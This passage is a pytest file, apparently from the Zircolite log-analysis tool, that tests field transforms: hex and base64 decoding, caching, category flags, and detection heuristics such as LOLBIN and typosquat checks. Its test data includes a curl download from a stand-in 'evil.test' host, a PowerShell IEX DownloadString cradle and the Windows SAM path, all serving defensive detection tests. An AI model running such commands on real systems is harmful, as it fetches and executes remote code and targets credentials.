    def test_custom_transforms_dir(self, tmp_path, test_logger):
        """Test custom transforms_dir path is respected."""
        custom_dir = tmp_path / "my_custom_transforms"
        custom_dir.mkdir()
        (custom_dir / "exclaim.py").write_text("def transform(param):\n    return param + '!'\n")

        config = {
            "exclusions": [], "useless": [None], "mappings": {},
            "alias": {}, "split": {},
            "transforms_enabled": True,
            "transforms_dir": "my_custom_transforms/",
            "transforms": {
                "TestField": [{
                    "info": "Exclaim",
                    "type": "python_file",
                    "file": "exclaim.py",
                    "alias": True,
                    "alias_name": "TestField_Exclaim",
                    "source_condition": ["json_input"]
                }]
            }
        }
        config_file = tmp_path / "config.json"
        config_file.write_text(json.dumps(config))
        args = make_args_config("json_input")
        processor = StreamingEventProcessor(
            config_file=str(config_file), args_config=args, logger=test_logger
        )
        result = processor._transform_value(processor.transforms["TestField"][0]["code"], "hello")
        assert result == "hello!"

    def test_python_file_no_file_key_warns(self, tmp_path, test_logger):
        """Test that python_file without 'file' key falls back to passthrough."""
        config = {
            "exclusions": [], "useless": [None], "mappings": {},
            "alias": {}, "split": {},
            "transforms_enabled": True,
            "transforms": {
                "TestField": [{
                    "info": "No file key",
                    "type": "python_file",
                    # 'file' key is intentionally missing
                    "alias": True,
                    "alias_name": "TestField_NoFile",
                    "source_condition": ["json_input"]
                }]
            }
        }
        config_file = tmp_path / "config.json"
        config_file.write_text(json.dumps(config))
        args = make_args_config("json_input")
        processor = StreamingEventProcessor(
            config_file=str(config_file), args_config=args, logger=test_logger
        )
        result = processor._transform_value(processor.transforms["TestField"][0]["code"], "hello")
        assert result == "hello"


class TestTransformCategories:
    """Tests for --all-transforms and --transform-category CLI options."""

    def test_all_transforms_enables_everything(self, tmp_path, test_logger):
        """Test that --all-transforms enables all defined transforms."""
        config = {
            "exclusions": [], "useless": [None], "mappings": {},
            "alias": {}, "split": {}, "transforms_enabled": True,
            "transforms": {
                "TestField": [
                    {"info": "t1", "type": "python",
                     "code": "def transform(param): return param.upper()",
                     "alias": True, "alias_name": "T1",
                     "source_condition": ["json_input"]},
                    {"info": "t2", "type": "python",
                     "code": "def transform(param): return param.lower()",
                     "alias": True, "alias_name": "T2",
                     "source_condition": ["json_input"]},
                ]
            },
            "enabled_transforms": ["T1"],  # Only T1 enabled by default
        }
        config_file = tmp_path / "config.json"
        config_file.write_text(json.dumps(config))

        # Without --all-transforms
        args = make_args_config("json_input")
        processor = StreamingEventProcessor(
            config_file=str(config_file), args_config=args, logger=test_logger
        )
        assert "T1" in processor.enabled_transforms_set
        assert "T2" not in processor.enabled_transforms_set

        # With --all-transforms
        args = make_args_config("json_input")
        args.all_transforms = True
        processor = StreamingEventProcessor(
            config_file=str(config_file), args_config=args, logger=test_logger
        )
        assert "T1" in processor.enabled_transforms_set
        assert "T2" in processor.enabled_transforms_set
        assert processor.transforms_enabled is True

    def test_transform_category_enables_category_transforms(self, tmp_path, test_logger):
        """Test that --transform-category enables transforms from the specified category."""
        config = {
            "exclusions": [], "useless": [None], "mappings": {},
            "alias": {}, "split": {}, "transforms_enabled": True,
            "transforms": {
                "TestField": [
                    {"info": "t1", "type": "python",
                     "code": "def transform(param): return 't1:' + param",
                     "alias": True, "alias_name": "T1",
                     "source_condition": ["json_input"]},
                    {"info": "t2", "type": "python",
                     "code": "def transform(param): return 't2:' + param",
                     "alias": True, "alias_name": "T2",
                     "source_condition": ["json_input"]},
                    {"info": "t3", "type": "python",
                     "code": "def transform(param): return 't3:' + param",
                     "alias": True, "alias_name": "T3",
                     "source_condition": ["json_input"]},
                ]
            },
            "enabled_transforms": [],
            "transform_categories": {
                "cat_a": ["T1", "T2"],
                "cat_b": ["T3"],
            }
        }
        config_file = tmp_path / "config.json"
        config_file.write_text(json.dumps(config))

        # Enable just cat_a
        args = make_args_config("json_input")
        args.transform_categories = ["cat_a"]
        processor = StreamingEventProcessor(
            config_file=str(config_file), args_config=args, logger=test_logger
        )
        assert "T1" in processor.enabled_transforms_set
        assert "T2" in processor.enabled_transforms_set
        assert "T3" not in processor.enabled_transforms_set

    def test_transform_category_multiple_categories(self, tmp_path, test_logger):
        """Test that multiple --transform-category flags combine."""
        config = {
            "exclusions": [], "useless": [None], "mappings": {},
            "alias": {}, "split": {}, "transforms_enabled": True,
            "transforms": {
                "TestField": [
                    {"info": "t1", "type": "python",
                     "code": "def transform(param): return 't1'",
                     "alias": True, "alias_name": "T1",
                     "source_condition": ["json_input"]},
                    {"info": "t2", "type": "python",
                     "code": "def transform(param): return 't2'",
                     "alias": True, "alias_name": "T2",
                     "source_condition": ["json_input"]},
                ]
            },
            "enabled_transforms": [],
            "transform_categories": {
                "cat_a": ["T1"],
                "cat_b": ["T2"],
            }
        }
        config_file = tmp_path / "config.json"
        config_file.write_text(json.dumps(config))

        args = make_args_config("json_input")
        args.transform_categories = ["cat_a", "cat_b"]
        processor = StreamingEventProcessor(
            config_file=str(config_file), args_config=args, logger=test_logger
        )
        assert "T1" in processor.enabled_transforms_set
        assert "T2" in processor.enabled_transforms_set

    def test_transform_category_unknown_warns(self, tmp_path, test_logger):
        """Test that unknown category name logs a warning."""
        config = {
            "exclusions": [], "useless": [None], "mappings": {},
            "alias": {}, "split": {}, "transforms_enabled": True,
            "transforms": {},
            "enabled_transforms": [],
            "transform_categories": {"cat_a": ["T1"]}
        }
        config_file = tmp_path / "config.json"
        config_file.write_text(json.dumps(config))

        args = make_args_config("json_input")
        args.transform_categories = ["nonexistent"]
        # Should not raise, just warn
        processor = StreamingEventProcessor(
            config_file=str(config_file), args_config=args, logger=test_logger
        )
        assert processor.transforms_enabled is True

    def test_transform_category_merges_with_existing(self, tmp_path, test_logger):
        """Test that --transform-category merges with existing enabled_transforms."""
        config = {
            "exclusions": [], "useless": [None], "mappings": {},
            "alias": {}, "split": {}, "transforms_enabled": True,
            "transforms": {
                "TestField": [
                    {"info": "t1", "type": "python",
                     "code": "def transform(param): return 't1'",
                     "alias": True, "alias_name": "T1",
                     "source_condition": ["json_input"]},
                    {"info": "t2", "type": "python",
                     "code": "def transform(param): return 't2'",
                     "alias": True, "alias_name": "T2",
                     "source_condition": ["json_input"]},
                ]
            },
            "enabled_transforms": ["T1"],  # T1 already enabled
            "transform_categories": {
                "cat_b": ["T2"],
            }
        }
        config_file = tmp_path / "config.json"
        config_file.write_text(json.dumps(config))

        args = make_args_config("json_input")
        args.transform_categories = ["cat_b"]
        processor = StreamingEventProcessor(
            config_file=str(config_file), args_config=args, logger=test_logger
        )
        # Both T1 (from enabled_transforms) and T2 (from category) should be enabled
        assert "T1" in processor.enabled_transforms_set
        assert "T2" in processor.enabled_transforms_set


class TestTransformCaching:
    """Tests for transform function caching."""

    def test_transform_func_cached(self, field_mappings_file_multi, test_logger, args_config_json_input):
        """Test that transform functions are properly cached."""
        processor = StreamingEventProcessor(
            config_file=field_mappings_file_multi,
            args_config=args_config_json_input,
            logger=test_logger
        )

        code = "def transform(param):\n    return param.upper()"

        # First call - should compile and cache
        func1 = processor._get_transform_func(code)
        assert func1 is not None

        # Second call - should return cached function
        func2 = processor._get_transform_func(code)
        assert func2 is func1  # Same object reference

        # Verify it works
        assert func1("hello") == "HELLO"

    def test_bytecode_cached(self, field_mappings_file_multi, test_logger, args_config_json_input):
        """Test that compiled bytecode is cached."""
        processor = StreamingEventProcessor(
            config_file=field_mappings_file_multi,
            args_config=args_config_json_input,
            logger=test_logger
        )

        code = "def transform(param):\n    return param.lower()"

        # Clear caches
        processor.compiled_code_cache.clear()
        processor._transform_func_cache.clear()

        # First call
        processor._get_transform_func(code)
        assert code in processor.compiled_code_cache

        # Bytecode should be cached
        bytecode = processor.compiled_code_cache[code]
        processor._get_transform_func(code)
        assert processor.compiled_code_cache[code] is bytecode


class TestHexToAsciiTransform:
    """Tests for hex to ASCII transformation (used in auditd logs)."""

    def test_hex_to_ascii_transform(self, tmp_path, test_logger):
        """Test hex to ASCII transformation for proctitle."""
        config = {
            "exclusions": [],
            "useless": [None],
            "mappings": {},
            "alias": {},
            "split": {},
            "transforms_enabled": True,
            "transforms": {
                "proctitle": [{
                    "info": "Proctitle HEX to ASCII",
                    "type": "python",
                    "code": "def transform(param):\n    return base64.b16decode(param, casefold=True).decode('ascii').replace('\\x00', ' ')",
                    "alias": False,
                    "alias_name": "",
                    "source_condition": ["auditd_input"],
                    "enabled": True
                }]
            }
        }
        config_file = tmp_path / "config.json"
        config_file.write_text(json.dumps(config))

        args = Namespace(evtx_input=False, json_input=False, auditd_input=True)
        processor = StreamingEventProcessor(
            config_file=str(config_file),
            args_config=args,
            logger=test_logger
        )

        # "ls -la" in hex: 6c73002d6c61
        result = processor._transform_value(
            "def transform(param):\n    return base64.b16decode(param, casefold=True).decode('ascii').replace('\\x00', ' ')",
            "6c73002d6c61"
        )
        assert result == "ls -la"

    def test_invalid_hex_returns_original(self, tmp_path, test_logger):
        """Test that invalid hex returns original value."""
        config = {
            "exclusions": [],
            "useless": [None],
            "mappings": {},
            "alias": {},
            "split": {},
            "transforms_enabled": True,
            "transforms": {}
        }
        config_file = tmp_path / "config.json"
        config_file.write_text(json.dumps(config))

        args = Namespace(evtx_input=False, json_input=False, auditd_input=True)
        processor = StreamingEventProcessor(
            config_file=str(config_file),
            args_config=args,
            logger=test_logger
        )

        result = processor._transform_value(
            "def transform(param):\n    return base64.b16decode(param, casefold=True).decode('ascii')",
            "not_valid_hex"
        )
        # Should return original on error
        assert result == "not_valid_hex"


class TestEdgeCases:
    """Tests for edge cases in transforms."""

    def test_transform_with_none_value(self, tmp_path, test_logger):
        """Test transform behavior with None values."""
        config = {
            "exclusions": [],
            "useless": [],  # Don't filter None
            "mappings": {},
            "alias": {},
            "split": {},
            "transforms_enabled": True,
            "transforms": {
                "TestField": [{
                    "info": "Handle None",
                    "type": "python",
                    "code": "def transform(param):\n    return 'was_none' if param is None else param",
                    "alias": False,
                    "alias_name": "",
                    "source_condition": ["json_input"],
                    "enabled": True
                }]
            }
        }
        config_file = tmp_path / "config.json"
        config_file.write_text(json.dumps(config))

        args = Namespace(evtx_input=False, json_input=True, auditd_input=False)
        processor = StreamingEventProcessor(
            config_file=str(config_file),
            args_config=args,
            logger=test_logger
        )

        result = processor._transform_value(
            "def transform(param):\n    return 'was_none' if param is None else param",
            None
        )
        assert result == "was_none"

    def test_transform_with_special_characters(self, tmp_path, test_logger):
        """Test transform with special characters."""
        config = {
            "exclusions": [],
            "useless": [None],
            "mappings": {},
            "alias": {},
            "split": {},
            "transforms_enabled": True,
            "transforms": {}
        }
        config_file = tmp_path / "config.json"
        config_file.write_text(json.dumps(config))

        args = Namespace(evtx_input=False, json_input=True, auditd_input=False)
        processor = StreamingEventProcessor(
            config_file=str(config_file),
            args_config=args,
            logger=test_logger
        )

        # Test with unicode
        result = processor._transform_value(
            "def transform(param):\n    return param.upper()",
            "héllo wörld 日本語"
        )
        assert result == "HÉLLO WÖRLD 日本語"

        # Test with escape sequences
        result = processor._transform_value(
            "def transform(param):\n    return param.replace('\\n', ' ')",
            "line1\nline2"
        )
        assert result == "line1 line2"

    def test_transform_with_very_long_string(self, tmp_path, test_logger):
        """Test transform with very long string input."""
        config = {
            "exclusions": [],
            "useless": [None],
            "mappings": {},
            "alias": {},
            "split": {},
            "transforms_enabled": True,
            "transforms": {}
        }
        config_file = tmp_path / "config.json"
        config_file.write_text(json.dumps(config))

        args = Namespace(evtx_input=False, json_input=True, auditd_input=False)
        processor = StreamingEventProcessor(
            config_file=str(config_file),
            args_config=args,
            logger=test_logger
        )

        long_string = "a" * 100000
        result = processor._transform_value(
            "def transform(param):\n    return str(len(param))",
            long_string
        )
        assert result == "100000"


class TestEnabledTransformsList:
    """Tests for the enabled_transforms list feature."""

    def test_enabled_transforms_list_controls_which_transforms_run(self, tmp_path, test_logger):
        """Test that only transforms in enabled_transforms list are executed."""
        config = {
            "exclusions": [],
            "useless": [None],
            "mappings": {},
            "alias": {},
            "split": {},
            "transforms_enabled": True,
            # Only enable Transform_A, not Transform_B
            "enabled_transforms": ["Transform_A"],
            "transforms": {
                "TestField": [
                    {
                        "info": "Transform A",
                        "type": "python",
                        "code": "def transform(param):\n    return 'A:' + param",
                        "alias": True,
                        "alias_name": "Transform_A",
                        "source_condition": ["json_input"],
                        "enabled": True  # This flag is ignored when enabled_transforms list exists
                    },
                    {
                        "info": "Transform B",
                        "type": "python",
                        "code": "def transform(param):\n    return 'B:' + param",
                        "alias": True,
                        "alias_name": "Transform_B",
                        "source_condition": ["json_input"],
                        "enabled": True  # This flag is ignored when enabled_transforms list exists
                    }
                ]
            }
        }
        config_file = tmp_path / "config.json"
        config_file.write_text(json.dumps(config))

        event = {"TestField": "value"}
        json_file = tmp_path / "events.json"
        json_file.write_text(json.dumps(event) + "\n")

        args = make_args_config("json_input")
        proc_config = ProcessingConfig(disable_progress=True)
        processor = StreamingEventProcessor(
            config_file=str(config_file),
            args_config=args,
            processing_config=proc_config,
            logger=test_logger
        )

        conn = sqlite3.connect(':memory:')
        processor.create_initial_table(conn)

        count = processor.process_file_streaming(conn, str(json_file), input_type='json')
        assert count == 1

        cursor = conn.cursor()
        cursor.execute("SELECT * FROM logs")
        columns = [desc[0] for desc in cursor.description]

        # Transform_A should be present (in enabled list)
        assert "Transform_A" in columns

        # Transform_B should NOT be present (not in enabled list)
        assert "Transform_B" not in columns

        conn.close()

    def test_enabled_transforms_matches_field_name_for_non_alias_transforms(self, tmp_path, test_logger):
        """Non-alias transforms (alias_name='') are named by their field in enabled_transforms.

        Regression: the default config lists 'proctitle'/'cmd' (field names) but the
        hot path only matched alias_name, so those transforms never ran.
        """
        config = {
            "exclusions": [],
            "useless": [None],
            "mappings": {},
            "alias": {},
            "split": {},
            "transforms_enabled": True,
            "enabled_transforms": ["proctitle"],
            "transforms": {
                "proctitle": [
                    {
                        "info": "Uppercase in place",
                        "type": "python",
                        "code": "def transform(param):\n    return param.upper()",
                        "alias": False,
                        "alias_name": "",
                        "source_condition": ["auditd_input"],
                        "enabled": True,
                    }
                ]
            }
        }
        config_file = tmp_path / "config.json"
        config_file.write_text(json.dumps(config))

        event = {"proctitle": "bash"}
        json_file = tmp_path / "events.json"
        json_file.write_text(json.dumps(event) + "\n")

        args = make_args_config("auditd_input")
        proc_config = ProcessingConfig(disable_progress=True)
        processor = StreamingEventProcessor(
            config_file=str(config_file),
            args_config=args,
            processing_config=proc_config,
            logger=test_logger
        )

        conn = sqlite3.connect(':memory:')
        processor.create_initial_table(conn)

        count = processor.process_file_streaming(conn, str(json_file), input_type='json')
        assert count == 1

        cursor = conn.cursor()
        cursor.execute('SELECT "proctitle" FROM logs')
        row = cursor.fetchone()
        assert row[0] == "BASH"  # in-place transform ran

        conn.close()

    def test_all_transforms_enables_non_alias_transforms(self, tmp_path, test_logger):
        """--all-transforms must collect non-alias transforms by field name."""
        config = {
            "exclusions": [],
            "useless": [None],
            "mappings": {},
            "alias": {},
            "split": {},
            "transforms_enabled": True,
            "enabled_transforms": [],  # nothing enabled by default
            "transforms": {
                "proctitle": [
                    {
                        "info": "Uppercase in place",
                        "type": "python",
                        "code": "def transform(param):\n    return param.upper()",
                        "alias": False,
                        "alias_name": "",
                        "source_condition": ["auditd_input"],
                        "enabled": True,
                    }
                ]
            }
        }
        config_file = tmp_path / "config.json"
        config_file.write_text(json.dumps(config))

        event = {"proctitle": "bash"}
        json_file = tmp_path / "events.json"
        json_file.write_text(json.dumps(event) + "\n")

        args = make_args_config("auditd_input")
        args.all_transforms = True
        args.transform_categories = None
        proc_config = ProcessingConfig(disable_progress=True)
        processor = StreamingEventProcessor(
            config_file=str(config_file),
            args_config=args,
            processing_config=proc_config,
            logger=test_logger
        )

        conn = sqlite3.connect(':memory:')
        processor.create_initial_table(conn)
        count = processor.process_file_streaming(conn, str(json_file), input_type='json')
        assert count == 1

        cursor = conn.cursor()
        cursor.execute('SELECT "proctitle" FROM logs')
        row = cursor.fetchone()
        assert row[0] == "BASH"

        conn.close()

    def test_empty_enabled_transforms_list_disables_all(self, tmp_path, test_logger):
        """Test that empty enabled_transforms list disables all transforms."""
        config = {
            "exclusions": [],
            "useless": [None],
            "mappings": {},
            "alias": {},
            "split": {},
            "transforms_enabled": True,
            "enabled_transforms": [],  # Empty list = no transforms
            "transforms": {
                "TestField": [{
                    "info": "Transform A",
                    "type": "python",
                    "code": "def transform(param):\n    return 'A:' + param",
                    "alias": True,
                    "alias_name": "Transform_A",
                    "source_condition": ["json_input"],
                    "enabled": True
                }]
            }
        }
        config_file = tmp_path / "config.json"
        config_file.write_text(json.dumps(config))

        event = {"TestField": "value"}
        json_file = tmp_path / "events.json"
        json_file.write_text(json.dumps(event) + "\n")

        args = make_args_config("json_input")
        proc_config = ProcessingConfig(disable_progress=True)
        processor = StreamingEventProcessor(
            config_file=str(config_file),
            args_config=args,
            processing_config=proc_config,
            logger=test_logger
        )

        conn = sqlite3.connect(':memory:')
        processor.create_initial_table(conn)

        count = processor.process_file_streaming(conn, str(json_file), input_type='json')
        assert count == 1

        cursor = conn.cursor()
        cursor.execute("SELECT * FROM logs")
        columns = [desc[0] for desc in cursor.description]

        # No transforms should run
        assert "Transform_A" not in columns

        conn.close()

    def test_missing_enabled_transforms_disables_all(self, tmp_path, test_logger):
        """Test that missing enabled_transforms list disables all transforms."""
        config = {
            "exclusions": [],
            "useless": [None],
            "mappings": {},
            "alias": {},
            "split": {},
            "transforms_enabled": True,
            # No enabled_transforms list - all transforms disabled
            "transforms": {
                "TestField": [
                    {
                        "info": "Transform A",
                        "type": "python",
                        "code": "def transform(param):\n    return 'A:' + param",
                        "alias": True,
                        "alias_name": "Transform_A",
                        "source_condition": ["json_input"]
                    }
                ]
            }
        }
        config_file = tmp_path / "config.json"
        config_file.write_text(json.dumps(config))

        event = {"TestField": "value"}
        json_file = tmp_path / "events.json"
        json_file.write_text(json.dumps(event) + "\n")

        args = make_args_config("json_input")
        proc_config = ProcessingConfig(disable_progress=True)
        processor = StreamingEventProcessor(
            config_file=str(config_file),
            args_config=args,
            processing_config=proc_config,
            logger=test_logger
        )

        conn = sqlite3.connect(':memory:')
        processor.create_initial_table(conn)

        count = processor.process_file_streaming(conn, str(json_file), input_type='json')
        assert count == 1

        cursor = conn.cursor()
        cursor.execute("SELECT * FROM logs")
        columns = [desc[0] for desc in cursor.description]

        # Without enabled_transforms list, transforms fall back to their individual
        # enabled flag (True by default), so Transform_A should run
        assert "Transform_A" in columns

        conn.close()


class TestStreamingProcessorTransformsEndToEnd:
    """End-to-end tests for transforms in StreamingEventProcessor."""

    def test_streaming_with_transforms_creates_alias_field(self, tmp_path, test_logger):
        """Test that streaming processor creates alias fields from transforms."""
        config = {
            "exclusions": [],
            "useless": [None],
            "mappings": {},
            "alias": {},
            "split": {},
            "transforms_enabled": True,
            "enabled_transforms": ["CommandLine_Upper"],  # Enable via list
            "transforms": {
                "CommandLine": [{
                    "info": "Uppercase CommandLine",
                    "type": "python",
                    "code": "def transform(param):\n    return param.upper()",
                    "alias": True,
                    "alias_name": "CommandLine_Upper",
                    "source_condition": ["json_input"]
                }]
            }
        }
        config_file = tmp_path / "config.json"
        config_file.write_text(json.dumps(config))

        event = {"CommandLine": "powershell.exe -c whoami"}
        json_file = tmp_path / "events.json"
        json_file.write_text(json.dumps(event) + "\n")

        args = make_args_config("json_input")
        proc_config = ProcessingConfig(disable_progress=True)
        processor = StreamingEventProcessor(
            config_file=str(config_file),
            args_config=args,
            processing_config=proc_config,
            logger=test_logger
        )

        conn = sqlite3.connect(':memory:')
        processor.create_initial_table(conn)

        count = processor.process_file_streaming(conn, str(json_file), input_type='json')

        assert count == 1

        cursor = conn.cursor()
        cursor.execute("SELECT CommandLine, CommandLine_Upper FROM logs")
        row = cursor.fetchone()

        assert row[0] == "powershell.exe -c whoami"
        assert row[1] == "POWERSHELL.EXE -C WHOAMI"

        conn.close()


class TestRealConfigTransforms:
    """End-to-end tests loading the shipped config/config.yaml."""

    def test_default_config_enables_auditd_proctitle_transform(self, tmp_path, test_logger):
        """The default enabled_transforms list must actually run proctitle decoding.

        Regression: enabled_transforms lists field names ('proctitle') but the hot
        path matched only alias_name (''), so the shipped defaults never ran.
        """
        config_path = Path(__file__).parent.parent / "config" / "config.yaml"
        args = make_args_config("auditd_input")
        proc_config = ProcessingConfig(disable_progress=True)
        processor = StreamingEventProcessor(
            config_file=str(config_path),
            args_config=args,
            processing_config=proc_config,
            logger=test_logger,
        )

        event = {"proctitle": "62617368"}  # hex for 'bash'
        json_file = tmp_path / "events.json"
        json_file.write_text(json.dumps(event) + "\n")

        conn = sqlite3.connect(':memory:')
        processor.create_initial_table(conn)
        count = processor.process_file_streaming(conn, str(json_file), input_type='json')
        assert count == 1

        cursor = conn.cursor()
        cursor.execute('SELECT "proctitle" FROM logs')
        row = cursor.fetchone()
        assert row[0] == "bash"
        conn.close()


# =============================================================================
# The transforms Zircolite actually ships
# =============================================================================

@pytest.fixture(scope="module")
def real_config():
    """The shipped config/config.yaml, parsed."""
    path = Path(__file__).parent.parent / "config" / "config.yaml"
    return yaml.safe_load(path.read_text())


def _normalise(code: str) -> str:
    """Compare transform bodies ignoring indentation and blank lines."""
    return "".join(code.split())


TRANSFORMS_DIR = Path(__file__).parent.parent / "config" / "transforms"
SHIPPED_TRANSFORMS = sorted(p.name for p in TRANSFORMS_DIR.glob("*.py"))

# Values chosen to exercise the awkward paths: empty, whitespace, no separator,
# not-hex, not-base64, and something long enough to trip a length bucket.
PROBE_VALUES = [
    "",
    "   ",
    "abc",
    "0",
    "notthex",
    "C:\\Windows\\System32\\cmd.exe /c whoami",
    "/usr/bin/env python3 -c 'x'",
    "CORP\\alice",
    "www.example.com",
    "1.2.3.4",
    "445",
    "%TEMP%\\dropper.exe",
    "a" * 1200,
]

_MD5 = "d41d8cd98f00b204e9800998ecf8427e"
_SHA256 = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
# "This is a longer secret string" -- long enough to clear the decoder's
# minimum length and false-positive guards
_B64 = "VGhpcyBpcyBhIGxvbmdlciBzZWNyZXQgc3RyaW5n"
_B64_PLAIN = "This is a longer secret string"

# (transform file, input, expected output)
TRANSFORM_EXPECTATIONS = [
    # -- length and entropy buckets --
    ("commandline_length.py", "short", "SHORT:5"),
    ("commandline_length.py", "a" * 250, "LONG:250"),
    ("commandline_length.py", "a" * 600, "VERY_LONG:600"),
    ("commandline_length.py", "a" * 1200, "EXTREME:1200"),
    # -- hashes --
    ("hash_md5.py", f"MD5={_MD5},SHA256={_SHA256}", _MD5),
    ("hash_md5.py", "no hashes here", ""),
    ("hash_sha256.py", f"MD5={_MD5},SHA256={_SHA256}", _SHA256),
    # -- base64 --
    ("commandline_b64decoded.py", f"powershell -enc {_B64}", _B64_PLAIN),
    ("commandline_b64decoded.py", "nothing encoded", ""),
    ("scriptblocktext_b64decoded.py", f"$x = '{_B64}'", _B64_PLAIN),
    ("payload_b64decoded.py", _B64, _B64_PLAIN),
    ("servicefilename_b64decoded.py", _B64, _B64_PLAIN),
    # -- decoding --
    ("targetfilename_urldecoded.py", "C%3A%5Ctemp%5Cx.txt", "C:\\temp\\x.txt"),
    ("targetfilename_urldecoded.py", "plain.txt", ""),
    ("cmd_cmd_hex_to_ascii.py", "6C73202D6C61", "ls -la"),
    ("cmd_cmd_hex_to_ascii.py", "notthex", "notthex"),
    ("proctitle_proctitle_hex_to_ascii.py", "6C73202D6C61", "ls -la"),
    # auditd separates arguments with NUL and writes lowercase hex
    ("proctitle_proctitle_hex_to_ascii.py", "6c73002d6c61", "ls -la"),
    ("proctitle_proctitle_hex_to_ascii.py", "/usr/bin/bash", "/usr/bin/bash"),
    ("commandline_hexstrings.py", "cmd /c echo 0x48,0x65,0x6c,0x6c,0x6f,0x21", "0x_HEX|DECODED:Hello!"),
    ("commandline_hexstrings.py", "payload 48656C6C6F20576F726C6421", "CONT_HEX|DECODED:Hello World!"),
    # -- path and name splitting; empty means "adds nothing over the source" --
    ("image_exename.py", "C:\\Windows\\System32\\cmd.exe", "cmd.exe"),
    ("image_exename.py", "cmd.exe", ""),
    ("parentimage_exename.py", "C:\\Windows\\explorer.exe", "explorer.exe"),
    ("user_domain.py", "CORP\\alice", "CORP"),
    ("user_domain.py", "alice", ""),
    ("user_name.py", "CORP\\alice", "alice"),
    ("queryname_tld.py", "www.example.com", "com"),
    ("queryname_tld.py", "localhost", ""),
    # -- classification --
    ("destinationport_category.py", "445", "SMB"),
    ("destinationport_category.py", "80", "HTTP"),
    ("destinationport_category.py", "65000", "EPHEMERAL"),
    ("logontype_description.py", "3", "NETWORK"),
    ("logontype_description.py", "10", "REMOTE_INTERACTIVE"),
    ("logontype_description.py", "99", "UNKNOWN:99"),
    # -- detection heuristics --
    ("targetfilename_doubleextension.py", "invoice.pdf.exe", "DOUBLE_EXT:pdf.exe"),
    ("targetfilename_sensitivefile.py", "C:\\Windows\\System32\\config\\SAM",
     "SENSITIVE:CREDENTIAL_STORE"),
    ("image_lolbinmatch.py", "C:\\Windows\\System32\\certutil.exe", "LOLBIN:certutil"),
    ("image_typosquatdetect.py", "C:\\Temp\\svch0st.exe",
     "TYPOSQUAT:svchost(HOMOGLYPH)"),
    ("queryname_typosquatdetect.py", "paypa1.com", "TYPOSQUAT_BANK:paypal(HOMOGLYPH,CHAR_SWAP)"),
    ("commandline_urls.py", "curl http://evil.test/a.ps1 -o b.ps1",
     "http://evil.test/a.ps1"),
    ("commandline_downloadcradle.py",
     "powershell IEX(New-Object Net.WebClient).DownloadString('http://x/y')",
     "DOWNLOADSTRING|WEBCLIENT"),
]


@pytest.fixture(scope="module")
def shipped_processor():
    """Processor built from the real config, for running shipped transforms."""
    args = argparse.Namespace(all_transforms=False, transform_categories=None)
    return StreamingEventProcessor(
        config_file=str(Path(__file__).parent.parent / "config" / "config.yaml"),
        args_config=args,
    )


class TestShippedTransformsAreWired:
    """config/config.yaml and config/transforms/ must not drift apart."""

    def test_there_are_transforms_to_test(self):
        assert len(SHIPPED_TRANSFORMS) > 40

    def test_every_referenced_file_exists(self, real_config):
        for category, items in (real_config.get("transforms") or {}).items():
            for entry in items:
                if entry.get("type") != "python_file":
                    continue
                name = entry["file"]
                assert (TRANSFORMS_DIR / name).is_file(), f"{category}: {name}"

    def test_unreferenced_files_still_match_their_inline_twin(self, real_config):
        """A file no entry loads is dead weight unless it mirrors an inline one.

        config.yaml keeps exactly one transform inline as a worked example of
        `type: python`, and ships the same code as a file. Two copies can
        drift, so if one exists it has to stay identical to the other.
        """
        referenced = {
            entry["file"]
            for items in (real_config.get("transforms") or {}).values()
            for entry in items
            if entry.get("type") == "python_file"
        }
        inline_bodies = [
            _normalise(entry["code"])
            for items in (real_config.get("transforms") or {}).values()
            for entry in items
            if entry.get("type") == "python" and entry.get("code")
        ]

        for orphan in sorted(set(SHIPPED_TRANSFORMS) - referenced):
            body = _normalise((TRANSFORMS_DIR / orphan).read_text())
            assert body in inline_bodies, (
                f"{orphan} is loaded by nothing and matches no inline transform"
            )


def _string_literals(source: str, first_line: int, last_line: int) -> list[str]:
    """Single-quoted literals between two 1-based line numbers."""
    body = "\n".join(source.splitlines()[first_line - 1:last_line])
    return re.findall(r"'([^']*)'", body)


def _typosquat_source() -> str:
    return (TRANSFORMS_DIR / "image_typosquatdetect.py").read_text()


def _typosquat_block(marker: str, end_marker: str) -> list[str]:
    source = _typosquat_source()
    lines = source.splitlines()
    start = next(i for i, line in enumerate(lines, 1) if marker in line)
    end = next(i for i, line in enumerate(lines[start:], start + 1) if end_marker in line)
    return _string_literals(source, start, end)


class TestTyposquatDetectDataIsReachable:
    """Data the typosquat transform can never act on is a silent gap.

    Every entry here is looked up against a value the code has already
    lower-cased, or compared against a length floor the code enforces itself.
    An entry on the wrong side of either is dead weight that reads as coverage.
    """

    def test_no_target_is_below_the_length_floor(self):
        """Targets shorter than the floor are skipped before comparison."""
        source = _typosquat_source()
        floor = int(re.search(r"if len\(target\) < (\d+):", source).group(1))
        targets = _typosquat_block("typosquat_targets = [", "]")
        unreachable = sorted({t for t in targets if len(t) < floor})
        assert unreachable == [], (
            f"these typosquat targets are never compared, the loop skips "
            f"anything under {floor} characters: {unreachable}"
        )

    def test_whitelist_is_lower_case(self):
        """`exe_name` is lower-cased before the lookup, so entries must be too."""
        source = _typosquat_source()
        assert ".lower()" in source
        entries = _typosquat_block("legit_whitelist = set([", "] + typosquat_targets)")
        mixed = sorted({w for w in entries if w != w.lower()})
        assert mixed == [], (
            f"these whitelist entries can never match a lower-cased exe name: {mixed}"
        )

    def test_whitelisted_names_are_not_flagged(self, shipped_processor):
        """The whitelist is what keeps legitimate binaries out of the report."""
        code = _typosquat_source()
        for name in ("RuntimeBroker", "runtimebroker", "wevtutil", "cmd", "wmic"):
            value = f"C:\\Windows\\System32\\{name}.exe"
            assert shipped_processor._transform_value(code, value) == "", (
                f"{name} is whitelisted but was flagged as a typosquat"
            )

    def test_every_reported_technique_is_named(self, shipped_processor):
        """A finding must say which technique fired, never an empty bracket."""
        code = _typosquat_source()
        for value in ("svch0st.exe", "1sass.exe", "chr0me.exe", "svchosts.exe",
                      "explore.exe", "powershel.exe"):
            result = shipped_processor._transform_value(code, value)
            if not result:
                continue
            for finding in result.split("|"):
                technique = finding.partition("(")[2].rstrip(")")
                assert technique, f"{value} produced a finding with no technique: {finding}"


def _global_reads(source: str) -> set[str]:
    """Names a transform reads but never binds, which only the sandbox can supply."""
    top = symtable.symtable(source, "<transform>", "exec")
    bound = {s.get_name() for s in top.get_symbols() if s.is_assigned() or s.is_imported()}
    reads = {s.get_name() for s in top.get_symbols() if s.is_referenced()}
    tables = list(top.get_children())
    while tables:
        table = tables.pop()
        tables.extend(table.get_children())
